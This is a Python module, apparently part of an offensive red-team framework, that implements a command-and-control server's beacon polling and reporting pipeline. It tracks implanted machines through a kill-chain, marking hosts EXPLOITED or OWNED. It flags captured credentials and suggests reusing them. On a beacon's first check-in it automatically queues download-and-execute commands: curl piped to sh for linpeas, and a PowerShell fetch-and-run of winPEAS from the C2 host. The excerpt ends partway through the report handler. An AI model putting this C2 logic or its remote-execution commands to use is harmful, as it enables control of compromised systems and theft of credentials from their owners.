"""Beacon command/result service for the C2 server.

Owns the poll (``send_command``) and report (``receive_result``)
pipelines: kill-chain check-in side effects, command queue serving,
result validation, CSV logging, engagement/conditional hooks and the
bidirectional knowledge ingest. The Flask routes in ``lazyc2.py`` stay
thin adapters so the test monkeypatch surface
(``lazyc2.send_command`` / ``lazyc2.receive_result``) is preserved.

Contracts:
    - :class:`BeaconRuntime` carries every lazyc2 module dependency;
      nothing here imports ``lazyc2`` (no cycles).
    - ``first_checkin`` advances the kill-chain once per new beacon and
      queues auto-privesc/discover when configured.
    - ``receive_result`` validates, logs, records and fans out one
      beacon report without touching the global Flask app.
"""

from __future__ import annotations

import csv
import hashlib
import json
import logging
import os
import shutil
import threading
import time
from collections.abc import Callable
from dataclasses import dataclass
from typing import Any

from flask import Response, jsonify, request

from modules.security_sanitizers import sanitize_client_id

_log = logging.getLogger(__name__)

DEFAULT_BEACON_TTL_SEC = 900.0
PRUNE_INTERVAL_SEC = 60.0
MAX_TRACKED_MARKERS = 4096
_LAST_SEEN: dict[str, float] = {}
_LAST_SEEN_LOCK = threading.Lock()
_LAST_PRUNE_AT: float = 0.0
_FIRST_CHECKIN: set[str] = set()
_FIRST_CHECKIN_LOCK = threading.Lock()
_CONNECTED_SEEN: set[str] = set()
_CONNECTED_SEEN_LOCK = threading.Lock()


def mark_beacon_connected(client_id: str) -> bool:
    """Return True exactly once per beacon for the ``beacon_connected`` hook.

    Firing the operator hook from the prunable liveness set would re-fire it
    every time a slow beacon is pruned and re-added. The hook can run operator
    actions, so it must be once-per-process like :func:`mark_first_checkin`.

    Args:
        client_id: Raw beacon id.

    Returns:
        True the first time this process sees a report from the beacon.
    """
    key = str(client_id)
    if not key:
        return False
    with _CONNECTED_SEEN_LOCK:
        if key in _CONNECTED_SEEN:
            return False
        if len(_CONNECTED_SEEN) >= MAX_TRACKED_MARKERS:
            return False
        _CONNECTED_SEEN.add(key)
        return True


def mark_first_checkin(client_id: str) -> bool:
    """Return True exactly once per beacon for the first-checkin side effects.

    The marker is independent of the prunable liveness set: a beacon that
    leaves and re-enters ``connected_clients`` (slow poll, dashboard sweep)
    never repeats the world-model/phase advance.

    Args:
        client_id: Raw beacon id.

    Returns:
        True the first time this process sees the beacon, False afterwards.
    """
    key = str(client_id)
    if not key:
        return False
    with _FIRST_CHECKIN_LOCK:
        if key in _FIRST_CHECKIN:
            return False
        if len(_FIRST_CHECKIN) >= MAX_TRACKED_MARKERS:
            return False
        _FIRST_CHECKIN.add(key)
        return True


def note_seen(client_id: str) -> None:
    """Record one beacon poll/report as the latest liveness signal.

    Args:
        client_id: Raw beacon id.
    """
    key = str(client_id)
    if not key:
        return
    with _LAST_SEEN_LOCK:
        _LAST_SEEN[key] = time.time()


def prune_stale(connected_clients: set, results: dict, ttl_sec: float | None = None) -> list[str]:
    """Drop beacons that have not polled or reported within the TTL.

    Beacons present before this process started get one TTL of grace
    (their last-seen stamp is seeded on first sight) instead of being
    dropped immediately. History stays on disk; only the in-memory
    "connected/active" views are pruned.

    Args:
        connected_clients: Mutable set of connected beacon ids.
        results: Mutable latest-result mapping.
        ttl_sec: Override for the TTL; defaults to 15 minutes.

    Returns:
        The beacon ids removed from the live views.
    """
    global _LAST_PRUNE_AT

    ttl = float(ttl_sec if ttl_sec is not None else DEFAULT_BEACON_TTL_SEC)
    now = time.time()
    dead: list[str] = []
    with _LAST_SEEN_LOCK:
        if now - _LAST_PRUNE_AT < PRUNE_INTERVAL_SEC:
            return dead
        _LAST_PRUNE_AT = now
        known = {str(item) for item in connected_clients} | {str(item) for item in results}
        for client_id in known:
            _LAST_SEEN.setdefault(client_id, now)
        for client_id, seen in list(_LAST_SEEN.items()):
            if now - float(seen) <= ttl:
                continue
            if client_id in known:
                dead.append(client_id)
            _LAST_SEEN.pop(client_id, None)
        for client_id in dead:
            try:
                connected_clients.discard(client_id)
                results.pop(client_id, None)
            except Exception:
                continue
    return dead


LINPEAS_CANDIDATES = (
    "/usr/share/peass/linpeas/linpeas.sh",
    "external/.exploit/privilege-escalation-awesome-scripts-suite/linPEAS/linpeas.sh",
    "external/linpeas.sh",
)
WINPEAS_CANDIDATES = (
    "/usr/share/peass/winpeas/winPEASx64.exe",
    "/usr/share/peass/winpeas/winPEASx86.exe",
    "/usr/share/peass/winpeas/winPEASany.exe",
    "external/.exploit/privilege-escalation-awesome-scripts-suite/winPEAS/winPEASx64.exe",
    "external/winPEASx64.exe",
)

REQUIRED_REPORT_KEYS = (
    "output",
    "command",
    "client",
    "pid",
    "hostname",
    "ips",
    "user",
    "discovered_ips",
    "result_portscan",
    "result_pwd",
)


@dataclass(frozen=True)
class BeaconRuntime:
    """Dependency bundle binding one service call to lazyc2 module state.

    Attributes:
        config: Active LazyConfig instance.
        base_dir: Repository root used for skills/modules sys.path setup.
        sessions_dir: Tenant-switchable ``sessions`` directory.
        allowed_directory: Beacon working directory (queue + result logs).
        connected_clients: Mutable set of connected beacon ids.
        bsb_clients: Mutable set of BlackSandBeacon beacon ids.
        results: Mutable dict of the latest result per beacon.
        pending_commands: Mutable dict of one-shot in-memory commands.
        store: On-disk beacon storage contract.
        debug_log: Lazyc2 debug logger.
        now_fn: ISO timestamp provider.
        signature_guard: HMAC beacon guard callable.
        decrypt_payload: AES payload decryptor.
        current_aes_key: Live master key provider.
        candidate_keys: Key history provider (current + archived).
        client_key: Pinned key provider for one beacon.
        remember_client_key: Persist the key that decrypted one report.
        encrypt_for: Per-client command encryptor.
        sanitize_id: Client-id sanitizer.
        sanitize_csv_field: CSV field sanitizer.
    """

    config: Any
    base_dir: str
    sessions_dir: str
    allowed_directory: str
    connected_clients: set
    bsb_clients: set
    results: dict
    pending_commands: dict
    store: Any
    debug_log: Any
    now_fn: Callable[[], str]
    signature_guard: Callable[[], Any]
    decrypt_payload: Callable[..., Any]
    current_aes_key: Callable[[], Any]
    candidate_keys: Callable[[], list[bytes]]
    client_key: Callable[[str], bytes | None]
    remember_client_key: Callable[[str, bytes], None]
    encrypt_for: Callable[[str, bytes], str]
    sanitize_id: Callable[[str], str]
    sanitize_csv_field: Callable[..., str]


def extract_first_ip(raw: str) -> str:
    """Extract the first valid IPv4 address from a comma-separated string."""
    import ipaddress

    for candidate in str(raw).split(","):
        clean = candidate.strip().strip("[]'\" ")
        try:
            ipaddress.IPv4Address(clean)
            return clean
        except Exception:
            continue
    return ""


def looks_like_credential(value: str) -> bool:
    """Check if a string looks like a captured credential."""
    candidate = str(value).strip()
    if not candidate:
        return False
    if len(candidate) < 6:
        return False
    has_user_pass = ":" in candidate and 2 <= len(candidate.split(":", 1)[0]) <= 128
    has_ntlm = "$" in candidate and len(candidate) >= 32
    has_hash = "$" in candidate and "$:" in candidate
    is_multiline = "\n" in candidate and has_user_pass
    is_path_only = candidate.startswith("/") or candidate.startswith("\\") or candidate.startswith("C:")
    if is_path_only and not has_user_pass:
        return False
    return has_user_pass or has_ntlm or has_hash or is_multiline


def normalise_platform(raw_platform: str) -> str:
    """Normalise a beacon platform string to linux/windows."""
    lowered = raw_platform.lower()
    if "linux" in lowered:
        return "linux"
    if "windows" in lowered or "win" in lowered:
        return "windows"
    return lowered


def _try_copy_privesc_tool(platform: str, sessions_dir: str) -> str | None:
    """Copy linpeas/winpeas to sessions/ from known local paths.

    Returns the destination filename when successful, None otherwise.
    """
    candidates = LINPEAS_CANDIDATES if platform == "linux" else WINPEAS_CANDIDATES
    for src in candidates:
        if os.path.isfile(src):
            dest = os.path.join(sessions_dir, os.path.basename(src))
            if not os.path.exists(dest):
                try:
                    shutil.copy2(src, dest)
                except OSError:
                    continue
            return os.path.basename(src)
    return None


def build_privesc_command(platform: str, config: Any, sessions_dir: str) -> str | None:
    """Build the download+execute command for linpeas (Linux) or winpeas (Windows).

    Tries to copy the tool locally first, then constructs a command that
    downloads from the C2 server with a public GitHub fallback.
    """
    lhost = str(getattr(config, "lhost", "127.0.0.1"))
    c2_port = str(getattr(config, "c2_port", "443"))
    base = f"https://{lhost}:{c2_port}"

    if platform == "linux":
        _try_copy_privesc_tool("linux", sessions_dir)
        return (
            f"(curl -sk {base}/s/linpeas.sh 2>/dev/null || "
            f"curl -sSL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh 2>/dev/null) "
            f"| sh 2>&1"
        )

    if platform == "windows":
        fname = _try_copy_privesc_tool("windows", sessions_dir) or "winPEASx64.exe"
        return (
            f"$wp=Join-Path $env:TEMP '{fname}'; "
            f"try{{iwr -Uri '{base}/s/{fname}' -OutFile $wp 2>$null}}catch{{}}; "
            f"if(Test-Path $wp){{& $wp 2>&1}}"
        )

    return None


def _queue_commands(rt: BeaconRuntime, client_id: str, commands: list[str]) -> bool:
    """Append commands to the beacon queue atomically, preserving existing entries."""
    try:
        from core.atomic_store import file_lock

        queue_path = rt.store.queue_path(client_id)
        with file_lock(queue_path):
            existing = rt.store.load_queue(client_id)
            for command in commands:
                if command not in existing:
                    existing.append(command)
            return rt.store.save_queue(client_id, existing)
    except Exception as exc:
        logging.debug("queue append failed: %s", exc)
        return False


def first_checkin(rt: BeaconRuntime, client_id: str) -> None:
    """Advance the kill-chain once per beacon, decoupled from poll liveness.

    The in-memory connected set is pruned by liveness TTL, so a slow but
    alive beacon can re-enter it and be mistaken for new. This gate keeps
    the world-model/phase advance exactly-once per process regardless of
    pruning. Auto-privesc is *not* queued here: the first stored result is
    the moment platform is known, and it owns that queue (see
    ``run_conditional_hooks``), so a fresh beacon still gets privesc without
    a duplicate after a prune.

    Args:
        rt: Active beacon runtime.
        client_id: Raw beacon client id.
    """
    if not mark_first_checkin(client_id):
        return
    try:
        records = rt.store.read_records(client_id, limit=1)
        primary_ip = ""
        if records:
            raw_ips = str(records[-1].get("ips", ""))
            primary_ip = raw_ips.split(",")[0].strip().strip("[]'\"") if raw_ips else ""
        if not primary_ip:
            primary_ip = ""
        from core.host_policy import is_world_host as _is_world_host

        if not _is_world_host(primary_ip):
            primary_ip = ""
        if primary_ip:
            from modules.world_model import HostState as HS
            from modules.world_model import get_world_model as get_wm

            wm = get_wm()
            wm.advance_host(primary_ip, HS.EXPLOITED)
            wm.add_note(primary_ip, f"Foothold via beacon {client_id}")
        from modules.killchain import KillChain as KC

        KC.advance_phase("exploit", host=primary_ip)
        logging.info("[killchain] Phase advanced to exploit via beacon GET %s", client_id)
    except Exception as exc:
        logging.debug("[killchain] GET advance failed: %s", exc)


def register_poll(rt: BeaconRuntime, client_id: str) -> bool:
    """Record one sealed-protocol poll as a live check-in.

    The LazyBeacon/2 poll route talks to the C2 without a result record,
    so it must update the same in-memory liveness views the legacy
    ``/command/`` handler maintains: otherwise a freshly launched beacon
    that polls correctly is never considered connected and a handoff
    waits out its whole check-in budget.

    Args:
        rt: Active beacon runtime.
        client_id: Raw beacon client id.

    Returns:
        True when this is the first poll seen for the client in this
        process (the ``first_checkin`` side effects ran), False otherwise.
    """
    note_seen(client_id)
    prune_stale(rt.connected_clients, rt.results)
    was_new = client_id not in rt.connected_clients
    rt.connected_clients.add(client_id)
    if was_new:
        first_checkin(rt, client_id)
    return was_new


def take_command(rt: BeaconRuntime, client_id: str) -> str:
    """Register one poll and return the command payload to deliver.

    Applies the same one-shot pending slot, on-disk queue head and
    redelivery gate as the legacy ``/command/`` handler, so both beacon
    transports deliver each command with identical duplicate bounds.

    Args:
        rt: Active beacon runtime.
        client_id: Raw beacon client id.

    Returns:
        The command payload (optionally ``LZID``-enveloped), or an empty
        string when nothing is deliverable this poll.
    """
    register_poll(rt, client_id)
    if client_id in rt.pending_commands:
        return str(rt.pending_commands.pop(client_id))
    try:
        rt.store.queue_path(client_id)
    except Exception:
        logging.info("Rejected invalid client_id in beacon poll")
        return ""
    command = rt.store.peek_next(client_id)
    delivery_id = _may_deliver(rt, client_id, command) if command else None
    if command and delivery_id is not None:
        return f"LZID:{delivery_id}:{command}" if client_id in _ID_CAPABLE else command
    logging.info(f"No command for client {client_id}")
    return ""


REDELIVERY_TIMEOUT_SEC = 300.0

# per-client last delivery: (command, monotonic time, attempt count, delivery id)
_LAST_DELIVERY: dict[str, tuple[str, float, int, str]] = {}
# clients whose reports carried a cmd_id field: they understand envelopes
_ID_CAPABLE: set[str] = set()
_clock: Callable[[], float] = time.monotonic


def _redelivery_timeout(rt: BeaconRuntime) -> float:
    """Seconds before an unacknowledged command is delivered again.

    Args:
        rt: Active beacon runtime.

    Returns:
        The configured timeout, or :data:`REDELIVERY_TIMEOUT_SEC`.
    """
    configured = getattr(rt.config, "beacon_redelivery_timeout_sec", None)
    try:
        timeout = float(configured) if configured is not None else REDELIVERY_TIMEOUT_SEC
    except (TypeError, ValueError):
        return REDELIVERY_TIMEOUT_SEC
    return timeout if timeout > 0 else REDELIVERY_TIMEOUT_SEC


def _may_deliver(rt: BeaconRuntime, client_id: str, command: str) -> str | None:
    """Rate-limit delivery of the queue head to one per timeout window.

    The head stays queued until the report acks it (never lost), but it is
    not handed out on every poll either: a beacon that crashed or lost its
    report gets it again only after the timeout, which bounds duplicate
    execution to that window.

    Args:
        rt: Active beacon runtime.
        client_id: Beacon client id.
        command: Queue head about to be delivered.

    Returns:
        The delivery id when this poll may deliver the command, else None.
        A redelivery keeps the original id so the beacon can skip it.
    """
    now = _clock()
    previous = _LAST_DELIVERY.get(client_id)
    if previous and previous[0] == command and now - previous[1] < _redelivery_timeout(rt):
        return None
    if previous and previous[0] == command:
        attempt, delivery_id = previous[2] + 1, previous[3]
    else:
        attempt = 1
        delivery_id = hashlib.sha256(f"{client_id}:{command}:{now:.6f}".encode()).hexdigest()[:16]
    _LAST_DELIVERY[client_id] = (command, now, attempt, delivery_id)
    if attempt > 1:
        logging.info("Redelivering command to %s (attempt %d)", client_id, attempt)
    return delivery_id


def send_command(rt: BeaconRuntime, client_id: str) -> Response:
    """Serve the next queued command to a beacon (the ``/command/`` handler).

    Args:
        rt: Active beacon runtime.
        client_id: Beacon client id from the poll path.

    Returns:
        The encrypted-command response.
    """
    signature_error = rt.signature_guard()
    if signature_error is not None:
        return signature_error
    command = take_command(rt, client_id)
    encrypted = rt.encrypt_for(client_id, command.encode())
    if command:
        return Response(encrypted)
    return Response(encrypted, mimetype="application/octet-stream")


def publish_shell_engagement(
    rt: BeaconRuntime,
    client_id: str,
    primary_ip: str,
    hostname: str,
    user: str,
    platform: str,
) -> None:
    """Publish the SHELL_OBTAINED engagement hook in a background thread.

    Fires once per client (idempotent upstream via the seen-beacons
    cache) and never delays the beacon response path.
    """
    modules_path = os.path.join(rt.base_dir, "modules")

    def _publish() -> None:
        try:
            import sys

            if modules_path not in sys.path:
                sys.path.insert(0, modules_path)
            from engagement_hooks import publish_shell_obtained

            publish_shell_obtained(
                client_id=client_id,
                primary_ip=primary_ip,
                hostname=hostname,
                user=user,
                platform=platform,
            )
            try:
                from modules.event_bus import EventCategory, LazyEvent, get_event_bus

                get_event_bus().publish(
                    LazyEvent(
                        category=EventCategory.BEACON,
                        event_type="beacon_registered",
                        source="c2",
                        payload={
                            "client_id": client_id,
                            "ip": primary_ip,
                            "hostname": hostname,
                            "user": user,
                            "platform": platform,
                        },
                        target=primary_ip,
                    )
                )
            except Exception:
                pass
        except Exception as exc:
            logging.debug(f"[engagement] publish_shell_obtained failed: {exc}")

    threading.Thread(target=_publish, daemon=True, name="engage-shell-hook").start()


def ingest_beacon_output(
    rt: BeaconRuntime,
    ips: str,
    hostname: str,
    command: str,
    output: str,
    user: str,
    raw_os: str,
) -> None:
    """Feed beacon output back into the knowledge pipeline (background).

    Writes ``sessions/<ip>/c2/<cmd_hash>/beacon.txt``, ingests into the
    FactStore, records the beacon's ground-truth OS and emits a
    BEACON_OUTPUT event. Never delays the beacon response.
    """
    skills = os.path.join(rt.base_dir, "skills")
    mods = os.path.join(rt.base_dir, "modules")

    def _ingest() -> None:
        try:
            import sys

            if skills not in sys.path:
                sys.path.insert(0, skills)
            if mods not in sys.path:
                sys.path.insert(0, mods)

            primary_ip = extract_first_ip(ips) or hostname

            cmd_slug = hashlib.sha256(command.encode()).hexdigest()[:8]
            out_dir = os.path.join(rt.sessions_dir, primary_ip, "c2", cmd_slug)
            os.makedirs(out_dir, exist_ok=True)
            beacon_file = os.path.join(out_dir, "beacon.txt")
            with open(beacon_file, "a") as beacon_handle:
                beacon_handle.write(f"# cmd: {command}\n# user: {user}\n{output}\n")

            from pathlib import Path

            from lazyown_facts import FactStore

            fact_store = FactStore()
            ingested = fact_store.ingest_text(Path(beacon_file), host_hint=primary_ip)
            if ingested:
                fact_store.save()
                logging.info(f"[c2-bidir] FactStore: {ingested} facts from beacon {primary_ip}")

            lowered_os = str(raw_os).lower()
            if "windows" in lowered_os:
                os_id, os_name = "2", "Windows"
            elif "linux" in lowered_os or "unix" in lowered_os:
                os_id, os_name = "1", "Linux"
            else:
                os_id, os_name = "4", "Unknown"

            if os_id != "4":
                _record_ground_truth_os(rt, primary_ip, os_id, os_name)

            _emit_beacon_output_event(primary_ip, command, user)
        except Exception as exc:
            logging.debug(f"[c2-bidir] ingest failed: {exc}")

    threading.Thread(target=_ingest, daemon=True, name="c2-bidir").start()


def _record_ground_truth_os(rt: BeaconRuntime, primary_ip: str, os_id: str, os_name: str) -> None:
    """Write the beacon-reported OS to sessions/os.json and the world model."""
    os_json_path = os.path.join(rt.sessions_dir, "os.json")
    try:
        os_entry = [
            {
                "id": os_id,
                "os": os_name,
                "ttl": 64 if os_id == "2" else 128,
                "state": "active",
                "source": "beacon",
            }
        ]
        with open(os_json_path, "w") as os_handle:
            json.dump(os_entry, os_handle, indent=4)
        logging.info(f"[c2-bidir] sessions/os.json updated: os={os_name} host={primary_ip} (beacon ground truth)")
    except Exception as exc:
        logging.debug(f"[c2-bidir] os.json write error: {exc}")

    wm_path = os.path.join(rt.sessions_dir, "world_model.json")
    try:
        from modules.world_model import read_state_dict, write_state_dict

        world_model = read_state_dict(wm_path)
        hosts = world_model.setdefault("hosts", {})
        host_entry = hosts.setdefault(primary_ip, {})
        if not host_entry.get("os_hint"):
            host_entry["os_hint"] = os_name.lower()
            write_state_dict(wm_path, world_model)
            logging.info(f"[c2-bidir] world_model.json os_hint={os_name.lower()} host={primary_ip}")
    except Exception as exc:
        logging.debug(f"[c2-bidir] world_model update error: {exc}")


def _emit_beacon_output_event(primary_ip: str, command: str, user: str) -> None:
    """Emit the BEACON_OUTPUT event through the event engine."""
    import datetime
    import uuid

    from event_engine import _append_event

    _append_event(
        {
            "id": uuid.uuid4().hex[:8],
            "timestamp": datetime.datetime.now(datetime.UTC).isoformat(),
            "type": "BEACON_OUTPUT",
            "severity": "info",
            "rule_id": "c2_beacon",
            "source": {"ip": primary_ip, "cmd": command[:80], "user": user},
            "suggest": f"New beacon output from {primary_ip}. Run facts_show(refresh=True).",
            "status": "pending",
        }
    )


def _register_hook_handlers(rt: BeaconRuntime, hook_engine: Any) -> None:
    """Register the run_command hook handlers that queue beacon commands."""
    if "run_command" in hook_engine._action_handlers:
        return

    allowed_dir = rt.allowed_directory

    def _queue_beacon_cmd(action: dict, ctx: dict) -> bool | None:
        cid = str(ctx.get("client_id", ""))
        command = str(action.get("command", ""))
        if not cid or not command:
            return None
        sanitized = sanitize_client_id(cid)
        queue_path = os.path.join(allowed_dir, f"cmd_{sanitized}.json")
        try:
            commands: list = []
            if os.path.isfile(queue_path):
                with open(queue_path) as queue_file:
                    commands = json.load(queue_file)
            commands.append(command)
            with open(queue_path, "w") as queue_file:
                json.dump(commands, queue_file)
            logging.info("[hooks] Queued beacon cmd for %s: %s", cid, command[:80])
            return True
        except Exception as exc:
            logging.warning("[hooks] Beacon queue failed: %s", exc)
            return None

    hook_engine.register_action_handler("run_command", _queue_beacon_cmd)
    hook_engine.register_action_handler("run_scan_command", _queue_beacon_cmd)


def _ingest_recon_results(
    rt: BeaconRuntime,
    hook_engine: Any,
    client_id: str,
    primary_ip: str,
    hostname: str,
    user: str,
    discovered_ips: str,
    result_portscan: str,
) -> None:
    """Ingest portscan/discovered-host results and queue follow-up scans."""
    try:
        from modules.beacon_recon import ingest_beacon_recon

        recon_stats = ingest_beacon_recon(
            primary_ip=primary_ip,
            discovered_ips=discovered_ips,
            portscan=result_portscan,
            hostname=hostname,
            user=user,
            client_id=client_id,
        )
        logging.info(
            "[beacon_recon] %s: %s",
            client_id,
            {key: recon_stats.get(key) for key in ("hosts", "services")},
        )
        for ps_host, ps_ports in (recon_stats.get("scanned") or {}).items():
            for ps_port in ps_ports:
                hook_engine.fire("service_detected", {"port": ps_port, "host": ps_host})
        recon_state = rt.store.load_recon_state(client_id)
        if recon_stats.get("discovered") and not recon_state.get("portscan_queued"):
            recon_state["portscan_queued"] = True
            rt.store.save_recon_state(client_id, recon_state)
            rt.store.enqueue(client_id, "portscan:")
            logging.info(
                "[beacon_recon] Queued portscan: for %s (%d live host(s))",
                client_id,
                len(recon_stats.get("discovered") or []),
            )
    except Exception as exc:
        logging.debug("[beacon_recon] ingest failed: %s", exc)


def _queue_first_checkin_tasks(rt: BeaconRuntime, client_id: str, platform: str) -> None:
    """Queue linpeas/winpeas and the discover sweep on first check-in."""
    commands: list[str] = []
    privesc_cmd = build_privesc_command(platform, rt.config, rt.sessions_dir)
    if privesc_cmd:
        commands.append(privesc_cmd)
        logging.info(
            "[privesc] Queued %s for %s: %.100s",
            "linpeas" if platform == "linux" else "winpeas",
            client_id,
            privesc_cmd,
        )
    recon_state = rt.store.load_recon_state(client_id)
    if not recon_state.get("discover_queued") and bool(getattr(rt.config, "auto_discover_on_checkin", False)):
        commands.append("discover:")
        recon_state["discover_queued"] = True
        logging.info("[beacon_recon] Queued discover: for %s", client_id)
    rt.store.save_recon_state(client_id, recon_state)
    if commands:
        _queue_commands(rt, client_id, commands)


def _check_root_privileges(hook_engine: Any, hctx: dict, primary_ip: str, output: str, user: str) -> None:
    """Advance the host to OWNED and fire privesc hooks when root/System shows up."""
    try:
        output_lower = str(output).lower()
        owns = (
            str(user).lower() == "root"
            or "uid=0(root)" in output_lower
            or ("uid=0(" in output_lower and "root" in output_lower)
            or "nt authority\\system" in output_lower
            or str(user).lower() == "nt authority\\system"
        )
        if not owns:
            return
        from modules.world_model import HostState as HS
        from modules.world_model import get_world_model as get_wm

        wm = get_wm()
        wm.advance_host(primary_ip, HS.OWNED)
        wm.add_note(primary_ip, "Privilege escalation successful: root/System obtained")
        logging.info("[killchain] Beacon %s already root/System — host OWNED", hctx.get("client_id"))
        hook_engine.fire("privilege_escalated", hctx)
        hook_engine.fire("host_owned", hctx)
    except Exception:
        pass


def _suggest_credential_reuse(primary_ip: str) -> None:
    """Log credential-reuse candidates in a background thread."""
    try:
        from modules.credential_reuse import get_credential_reuse_engine
        from modules.state_manager import StateManager

        def _suggest() -> None:
            engine = get_credential_reuse_engine()
            state = StateManager()
            candidates = engine.suggest_from_state_manager(state, limit=10)
            if candidates:
                logging.info("[cred_reuse]\n%s", engine.get_summary(candidates))

        threading.Thread(target=_suggest, daemon=True).start()
    except Exception:
        pass


def run_conditional_hooks(
    rt: BeaconRuntime,
    client_id: str,
    primary_ip: str,
    hostname: str,
    user: str,
    platform: str,
    command: str,
    output: str,
    result_pwd: str,
    result_portscan: str,
    discovered_ips: str,
    first_result: bool = False,
) -> None:
    """Fire the operator-defined conditional-hook rules for one report.

    Args:
        rt: Active beacon runtime.
        client_id: Sanitized beacon client id.
        primary_ip: Beacon primary IP (or hostname fallback).
        hostname: Reported hostname.
        user: Reported user.
        platform: Normalised platform string.
        command: Executed command.
        output: Command output (bounded to 500 chars upstream).
        result_pwd: Captured password field.
        result_portscan: Captured portscan field.
        discovered_ips: Captured discovered-hosts field.
        first_result: True on the first stored result for the beacon; this
            is when platform is known, so it owns the privesc/discover queue
            independently of the prunable liveness set.
    """
    from modules.conditional_hooks import get_hook_engine

    hook_engine = get_hook_engine()
    hook_engine.set_placeholders(
        {
            "rhost": str(getattr(rt.config, "rhost", "")),
            "lhost": str(getattr(rt.config, "lhost", "")),
            "domain": str(getattr(rt.config, "domain", "")),
        }
    )
    _register_hook_handlers(rt, hook_engine)

    hctx = {
        "client_id": str(client_id),
        "ip": primary_ip,
        "hostname": str(hostname),
        "user": str(user),
        "platform": normalise_platform(str(platform)),
        "command": str(command),
        "output": str(output)[:500],
    }

    if mark_beacon_connected(client_id):
        hook_engine.fire("beacon_connected", hctx)

    try:
        from modules.world_model import HostState as HS
        from modules.world_model import get_world_model as get_wm

        wm = get_wm()
        wm.advance_host(primary_ip, HS.EXPLOITED)
        wm.add_note(primary_ip, f"Foothold: {str(user)} via {str(platform)}")
        logging.info("[world_model] Advanced %s to EXPLOITED (foothold)", primary_ip)
        from modules.killchain import KillChain as KC

        KC.advance_phase("exploit", host=primary_ip)
        logging.info("[killchain] Phase advanced to exploit via beacon %s", client_id)
    except Exception as exc:
        logging.debug("[world_model] advance failed: %s", exc)

    hook_engine.fire("command_executed", hctx)

    if first_result and (
        bool(getattr(rt.config, "auto_privesc_on_checkin", False))
        or bool(getattr(rt.config, "auto_discover_on_checkin", False))
    ):
        try:
            _queue_first_checkin_tasks(rt, client_id, normalise_platform(str(platform)))
        except Exception as exc:
            logging.debug("[privesc] Queue failed: %s", exc)

    _check_root_privileges(hook_engine, hctx, primary_ip, output, user)

    if result_pwd and looks_like_credential(str(result_pwd)):
        hook_engine.fire("credential_captured", hctx)
        _suggest_credential_reuse(primary_ip)

    if result_portscan or discovered_ips:
        _ingest_recon_results(
            rt,
            hook_engine,
            client_id,
            primary_ip,
            hostname,
            user,
            discovered_ips,
            result_portscan,
        )


def receive_result(rt: BeaconRuntime, client_id: str) -> Any:
    """Receive and process one beacon report (the ``/command/`` POST handler).

    Args:
        rt: Active beacon runtime.
        client_id: Beacon client id from the poll path.

    Returns:
        The Flask response for the report.
    """
    signature_error = rt.signature_guard()
    if signature_error is not None:
        return signature_error
    note_seen(client_id)
    prune_stale(rt.connected_clients, rt.results)
    try:
        logging.info(f"Receiving result from client {client_id}")
        encrypted_data = request.get_data()
        data = None
        used_key = None
        keys: list[bytes] = []
        pinned = rt.client_key(client_id)
        if pinned:
            keys.append(pinned)
        for key in rt.candidate_keys():
            if key not in keys:
                keys.append(key)
        for key in keys:
            try:
                data = json.loads(rt.decrypt_payload(encrypted_data, key=key))
            except Exception:
                data = None
                continue
            if isinstance(data, dict):
                used_key = key
                break
        if isinstance(data, dict) and used_key:
            rt.remember_client_key(client_id, used_key)
        if not isinstance(data, dict):
            # BlackSandBeacon protocol: HKDF-derived key + replay envelope.
            from modules.bsb_compat import decrypt_bsb_report

            data = None
            for key in keys:
                try:
                    data, bsb_counter, _bsb_ts = decrypt_bsb_report(encrypted_data, key)
                except ValueError:
                    continue
                if isinstance(data, dict):
                    used_key = key
                    break
            if not isinstance(data, dict):
                logging.warning(f"BSB report from {client_id} rejected: no historical key decrypts it")
                return jsonify(
                    {"status": "error", "message": "Report could not be decrypted; re-register the beacon"}
                ), 400
            rt.remember_client_key(client_id, used_key)
            rt.bsb_clients.add(str(client_id))
            logging.info(f"BSB report from {client_id} (counter={bsb_counter})")
        if client_id not in rt.connected_clients:
            rt.connected_clients.add(client_id)
            if rt.config.enable_c2_debug:
                rt.debug_log.info(f"New client connected: {client_id}")
        if not data or not all(key in data for key in REQUIRED_REPORT_KEYS):
            return jsonify({"status": "error", "message": "Invalid data format"}), 400

        output = data["output"]
        client = data["client"]
        pid = data["pid"]
        hostname = data["hostname"]
        ips = data["ips"]
        user = data["user"]
        discovered_ips = data["discovered_ips"]
        result_portscan = data["result_portscan"]
        result_pwd = data["result_pwd"]
        command = data["command"]

        if not command or not client_id:
            return jsonify({"status": "error", "message": "Required fields cannot be empty"}), 400
        if output is None:
            output = ""
        elif not isinstance(output, str):
            output = str(output)

        if not isinstance(client_id, str):
            return jsonify({"status": "error", "message": "Invalid client_id type"}), 400

        sanitized_client_id = rt.sanitize_id(client_id)
        if not sanitized_client_id or sanitized_client_id != client_id:
            return jsonify({"status": "error", "message": "Invalid client_id format"}), 400

        if "cmd_id" in data:
            _ID_CAPABLE.add(client_id)
        if rt.store.ack(sanitized_client_id, command):
            _LAST_DELIVERY.pop(client_id, None)
            logging.info("Acked command for %s: %s", client_id, command[:80])

        try:
            allowed_directory_abs = os.path.abspath(rt.allowed_directory)
            filename = f"{sanitized_client_id}.log"
            csv_file = os.path.join(allowed_directory_abs, filename)
            csv_file_abs = os.path.abspath(csv_file)
            if not csv_file_abs.startswith(allowed_directory_abs + os.sep):
                return jsonify({"status": "error", "message": "Invalid file path"}), 403

            if not os.access(allowed_directory_abs, os.W_OK):
                return jsonify({"status": "error", "message": "Permission denied"}), 403

        except Exception:
            if rt.config.enable_c2_debug:
                rt.debug_log.info("[ERROR] Path validation error")
            return jsonify({"status": "error", "message": "Path validation error"}), 500

        try:
            file_exists = os.path.isfile(csv_file_abs)
            with open(csv_file_abs, "a", newline="") as result_handle:
                writer = csv.writer(result_handle)
                if not file_exists:
                    writer.writerow(
                        [
                            "client_id",
                            "os",
                            "pid",
                            "hostname",
                            "ips",
                            "user",
                            "discovered_ips",
                            "result_portscan",
                            "result_pwd",
                            "command",
                            "output",
                        ]
                    )

                safe_data = [
                    rt.sanitize_csv_field(sanitized_client_id),
                    rt.sanitize_csv_field(client, maxlen=100),
                    rt.sanitize_csv_field(pid, maxlen=20),
                    rt.sanitize_csv_field(hostname, maxlen=100),
                    rt.sanitize_csv_field(ips, maxlen=100),
                    rt.sanitize_csv_field(user, maxlen=50),
                    rt.sanitize_csv_field(discovered_ips, maxlen=1000),
                    rt.sanitize_csv_field(result_portscan, maxlen=1000),
                    rt.sanitize_csv_field(result_pwd, maxlen=1000),
                    rt.sanitize_csv_field(command, maxlen=500),
                    rt.sanitize_csv_field(output, maxlen=1000),
                ]
